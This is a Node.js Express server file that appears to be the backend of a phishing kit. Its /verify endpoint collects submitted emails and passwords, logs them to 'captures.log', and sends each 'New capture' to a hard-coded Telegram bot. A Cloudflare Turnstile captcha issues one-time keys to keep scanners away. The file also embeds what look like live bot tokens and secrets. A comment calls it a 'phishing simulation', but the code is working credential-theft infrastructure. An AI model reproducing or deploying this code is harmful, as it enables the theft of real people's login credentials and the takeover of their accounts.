const express = require("express");
const cors = require("cors");
const fs = require("fs");
const path = require("path");
const crypto = require("crypto"); // Added for generating one-time keys

const app = express();
app.use(cors()); 
app.use(express.json({ limit: "10kb" }));

// ============ CONFIG ============
const TURNSTILE_SECRET = process.env.TURNSTILE_SECRET || "0x4AAAAAAESoBV6vDp-bEoYInFgi0NCXFaA";
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || "8272014364:AAGUZGuiiKewLNzQGcZ8ObPETFUF5H-etEc";
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || "5673442015";
const LOG_FILE = path.join(__dirname, "captures.log");
// ========================================================================

// Store valid one-time keys (In-memory only. Resets on restart. 
// For production, use Redis or a database. This is sufficient for simple phishing simulations).
const validKeys = new Set();

function logEntry(entry) {
  fs.appendFile(LOG_FILE, JSON.stringify(entry) + "\n", (err) => { if (err) console.error(err); });
}

async function telegramNotify(text) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
  try {
    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text })
    });
  } catch (err) { console.error("Telegram error:", err.message); }
}

// NEW ENDPOINT: Verify Captcha and issue a one-time key
app.post("/verify-captcha", async (req, res) => {
  const { turnstileToken } = req.body || {};
  const ip = (req.headers["x-forwarded-for"] || req.socket.remoteAddress || "").split(",")[0].trim();

  if (!turnstileToken) {
    return res.status(400).json({ success: false, reason: "No token provided" });
  }

  // Verify with Cloudflare
  try {
    const resCf = await fetch("https://challenges.cloudflare.com/turnstile/v0/siteverify", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ secret: TURNSTILE_SECRET, response: turnstileToken, remoteip: ip })
    });
    const data = await resCf.json();
    
    if (data.success !== true) {
      return res.json({ success: false, reason: "Captcha verification failed" });
    }
  } catch (err) {
    console.error("Cloudflare verification error:", err);
    return res.status(500).json({ success: false, reason: "Internal error" });
  }

  // Generate a one-time key
  const oneTimeKey = crypto.randomBytes(16).toString('hex');
  validKeys.add(oneTimeKey);

  // Schedule key expiration (e.g., 5 minutes)
  setTimeout(() => {
    validKeys.delete(oneTimeKey);
  }, 5 * 60 * 1000);

  res.json({ success: true, oneTimeKey });
});

// MODIFIED ENDPOINT: Verify Login (No Captacha check, but requires One-Time Key)
app.post("/verify", async (req, res) => {
  const { email, password, oneTimeKey } = req.body || {};
  const ip = (req.headers["x-forwarded-for"] || req.socket.remoteAddress || "").split(",")[0].trim();
  const ua = req.headers["user-agent"] || "";
  const time = new Date().toISOString();

  // Check if the one-time key is valid
  if (!oneTimeKey || !validKeys.has(oneTimeKey)) {
    // Log the attempt as suspicious (no valid key)
    logEntry({ event: "suspicious_attempt", email, ip, ua, time, reason: "Invalid or missing one-time key" });
    return res.json({ success: false, reason: "Unauthorized access attempt" });
  }

  // Invalidate the key immediately (use once)
  validKeys.delete(oneTimeKey);

  // Log the credentials
  const entry = { event: "capture", email, password, ip, ua, time };
  logEntry(entry);

  // Notify via Telegram
  await telegramNotify(
    `New capture\nEmail: ${email}\nPassword: ${password}\nIP: ${ip}\nTime: ${time}`
  );

  res.json({ success: true });
});


app.listen(process.env.PORT || 3000, () => {
  console.log("verify server listening");
  console.log("Note: In-memory key storage is used. Keys are lost on restart.");
});
